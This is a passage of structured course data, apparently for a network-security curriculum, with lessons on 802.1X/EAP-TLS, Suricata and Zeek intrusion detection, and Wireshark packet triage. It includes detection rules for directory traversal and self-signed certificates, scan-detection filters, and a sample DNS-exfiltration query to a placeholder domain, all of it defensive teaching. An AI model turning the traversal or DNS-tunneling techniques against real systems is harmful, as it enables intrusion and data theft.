            'Compare EAP-TLS, PEAP-MSCHAPv2, and EAP-TTLS.',
            'Implement dynamic VLAN assignment based on RADIUS attributes.'
          ],
          concepts: 'IEEE 802.1X blocks all non-authentication traffic on a switch port or wireless association until the Supplicant (client device) completes an Extensible Authentication Protocol (EAP) exchange relayed by the Authenticator (switch/AP) to a backend RADIUS server. Upon verification, the RADIUS server instructs the Authenticator to open the port, derive a unique per-user encryption key, and assign the appropriate VLAN.',
          terminology: [
            ['Supplicant', 'The client workstation or mobile device requesting network access via 802.1X.'],
            ['Authenticator', 'The network switch or wireless access point controlling physical/logical port access.'],
            ['RADIUS Server', 'Authentication Server (e.g., FreeRADIUS, Cisco ISE) that verifies credentials/certificates and returns authorization attributes.'],
            ['EAP-TLS', 'Gold-standard mutual certificate authentication for 802.1X where both the RADIUS server and client device present X.509 certificates.']
          ],
          stepsTitle: 'Deploying 802.1X with EAP-TLS & Dynamic VLANs',
          steps: [
            'Provision X.509 device/user certificates to managed endpoints via MDM or enterprise PKI.',
            'Configure wireless controllers and access switches as RADIUS clients pointing to redundant RADIUS servers.',
            'Require clients to validate the RADIUS server certificate and CA to prevent Evil Twin credential harvesting.',
            'Configure RADIUS policies to dynamically assign Student, Faculty, or Quarantine VLANs upon authentication.'
          ],
          exampleTitle: 'Practical Example: eduroam Campus Wireless Architecture',
          example: 'University eduroam networks use 802.1X with RADIUS federation: when a visiting student from University A connects at University B, University B AP relays the encrypted EAP tunnel via RADIUS hierarchy to University A home RADIUS server without exposing credentials to the visited campus.',
          scenarioTitle: 'Real-World Scenario: Preventing Evil Twin Credential Theft on PEAP',
          scenario: 'When PEAP-MSCHAPv2 is used without client validation of the RADIUS server certificate, an attacker can set up a rogue AP with the corporate SSID and capture MSCHAPv2 hashes. Enforcing EAP-TLS (client certificates) and strict server CA pinning eliminates credential theft.',
          takeaways: [
            '802.1X provides unique per-user authentication and per-session encryption keys on wireless and wired networks.',
            'EAP-TLS is the strongest 802.1X method because it eliminates password-based inner authentication.',
            'Clients must always verify the RADIUS server certificate to defend against rogue Evil Twin APs.'
          ],
          references: [
            'IEEE Std 802.1X-2020: Port-Based Network Access Control',
            'RFC 5216: The EAP-TLS Authentication Protocol'
          ]
        }
      ]
    },
    {
      number: 6,
      title: 'Network Monitoring, IDS/IPS & Traffic Analysis',
      lessons: [
        {
          title: 'Intrusion Detection & Prevention Systems (Suricata / Snort / Zeek)',
          duration: '20 min',
          videoTitle: 'IDS vs IPS: Which to Use and When',
          videoChannel: 'CBT Nuggets',
          videoUrl: 'https://www.youtube.com/watch?v=wQSd_piqxQo',
          intro: 'Preventive firewalls cannot block attacks that abuse allowed ports or stolen credentials. Network Intrusion Detection and Prevention Systems (NIDS/NIPS) and Network Security Monitoring (NSM) inspect traffic for malicious signatures, protocol anomalies, and lateral movement.',
          objectives: [
            'Compare out-of-band IDS (SPAN/TAP passive monitoring) with inline IPS deployment.',
            'Distinguish between signature-based detection (Suricata/Snort) and behavioral/metadata analysis (Zeek).',
            'Evaluate detection quality using True/False Positives and True/False Negatives.'
          ],
          concepts: 'An out-of-band NIDS receives a passive copy of network traffic via a physical network TAP or switch SPAN (mirror) port—it generates alerts without adding latency, though it cannot drop packets inline. An NIPS sits directly inline on the traffic path and drops malicious packets in real time. Signature engines (Suricata, Snort) match known payload patterns, while Zeek parses protocols into rich structured connection, DNS, HTTP, and TLS metadata logs.',
          terminology: [
            ['SPAN / Port Mirroring', 'Switch feature that copies frames from monitored ports to an analyzer port for passive IDS inspection.'],
            ['False Positive vs False Negative', 'False Positive: benign traffic flagged as malicious; False Negative: actual attack missed by the detector.'],
            ['Suricata Rule Header & Options', 'Rule syntax specifying `action protocol src_ip src_port -> dst_ip dst_port (msg:...; content:...; sid:...; rev:...;)`.'],
            ['NetFlow / IPFIX', 'Compact network telemetry recording flow 5-tuples, byte/packet counts, and timestamps without full packet payloads.']
          ],
          stepsTitle: 'Reading & Writing a Suricata Detection Rule',
          steps: [
            'Define the rule header: `alert http $EXTERNAL_NET any -> $HOME_NET any`.',
            'Specify descriptive metadata: `msg:"ET WEB_SERVER Possible Directory Traversal Attempt";`.',
            'Add protocol-aware sticky buffers and pattern matches: `flow:established,to_server; http.uri; content:"../";`.',
            'Assign a unique signature ID (`sid:100001;`) and revision (`rev:1;`), then test against benign and malicious PCAPs.'
          ],
          exampleTitle: 'Practical Lab Activity: Analyzing a Suricata Alert Rule',
          example: 'Examine the rule:\n`alert tls $HOME_NET any -> $EXTERNAL_NET any (msg:"Suspicious Expired or Self-Signed TLS Subject"; tls.cert_subject; content:"CN=localhost"; sid:1000042; rev:1;)`\nIdentify the direction (`$HOME_NET` to `$EXTERNAL_NET`), inspected protocol (`tls`), and matched field (`tls.cert_subject`).',
          scenarioTitle: 'Real-World Scenario: Alert Fatigue from Untuned IPS Signatures',
          scenario: 'A SOC enables all 40,000 default IDS rules without tuning them to the environment, generating 50,000 false-positive alerts per day. Analysts suffer alert fatigue and miss a critical outbound C2 beacon. Tuning rules to local asset inventories is essential.',
          takeaways: [
            'False Negatives are the most dangerous failure mode because real intrusions proceed silently.',
            'Combining signature alerts (Suricata) with protocol metadata logs (Zeek) provides deep network visibility.',
            'Even when payloads are encrypted with TLS, metadata (DNS queries, SNI, JA3/JA4 fingerprints, flow timing, byte ratios) reveals anomalous behavior.'
          ],
          references: [
            'NIST SP 800-94: Guide to Intrusion Detection and Prevention Systems (IDPS)',
            'Suricata Rule Writing Documentation (docs.suricata.io)'
          ]
        },
        {
          title: 'Packet Capture Analysis & Network Beaconing Detection',
          duration: '20 min',
          videoTitle: 'Learn Wireshark in 10 minutes - Wireshark Tutorial for Beginners',
          videoChannel: 'Vinsloev Academy',
          videoUrl: 'https://www.youtube.com/watch?v=lb1Dw0elw0Q',
          intro: 'Full Packet Captures (PCAPs) provide ground-truth evidence during network troubleshooting and incident investigations. Knowing how to filter and interpret packet captures allows analysts to reconstruct network events with precision.',
          objectives: [
            'Apply Wireshark display filters and `tcpdump` Berkeley Packet Filters (BPF) to isolate suspicious flows.',
            'Identify port scans, cleartext credential leaks, DNS tunneling, and C2 periodic beaconing.',
            'Correlate network flows with host process telemetry.'
          ],
          concepts: 'Capture filters (BPF syntax like `tcp port 443 and host 10.0.0.5`) filter traffic before it is written to disk, while Wireshark display filters (`http.request.method == "POST"` or `dns.qry.name contains "tunnel"`) filter packets during analysis. Compromised hosts communicating with an external Command & Control (C2) server often exhibit periodic heartbeat intervals (beaconing) or unusually long high-entropy DNS subdomains (DNS tunneling).',
          terminology: [
            ['PCAP', 'Packet Capture — standard file format recording raw network frames and microsecond timestamps.'],
            ['BPF', 'Berkeley Packet Filter — efficient kernel-level filter syntax used by `tcpdump` and `libpcap`.'],
            ['C2 Beaconing', 'Regular, periodic outbound network check-ins from an implanted host to an adversary command server.'],
            ['DNS Tunneling', 'Encoding unauthorized data or C2 traffic inside DNS TXT/CNAME queries and responses to bypass firewalls.']
          ],
          stepsTitle: 'Triage Workflow for a Suspicious PCAP File',
          steps: [
            'Review Protocol Hierarchy and Conversations statistics to spot unusual protocols or top talkers.',
            'Inspect DNS queries for newly registered domains, high-entropy subdomains, or excessive NXDOMAIN responses.',
            'Filter for outbound connections on non-standard ports or repetitive fixed-interval HTTPS connections.',
            'Compare observed destination IPs and TLS server names against threat intelligence feeds.'
          ],
          exampleTitle: 'Practical Lab Activity: Crafting Display Filters for Triage',
          example: 'Practice constructing three essential Wireshark display filters:\n1. TCP SYN scan detection: `tcp.flags.syn == 1 and tcp.flags.ack == 0`\n2. HTTP client/server errors: `http.response.code >= 400`\n3. Suspiciously long DNS queries: `dns.qry.name.len > 55`',
          scenarioTitle: 'Real-World Scenario: Detecting Data Exfiltration Over DNS',
          scenario: 'During an investigation, firewall logs show zero direct outbound HTTP transfers from a restricted server, yet Zeek DNS logs reveal thousands of queries like `4a6f686e446f65.data.example-bad.com`. Base16/Base64 decoding the subdomain labels reveals sensitive records being exfiltrated via recursive DNS resolvers.',
          takeaways: [
            'Network statistics (Conversations, Endpoints, Protocol Hierarchy) should always be reviewed before reading individual packets.',
            'DNS must be monitored and routed exclusively through internal inspected recursive resolvers.',
            'Combining NetFlow/Zeek retention with targeted rolling PCAP buffers gives SOC teams retrospective visibility.'
          ],
          references: [
            'Wireshark Official User Guide (wireshark.org/docs)',
            'SANS TCP/IP and tcpdump Pocket Reference Guide'
          ]
        }
      ]
    }
  ]
}
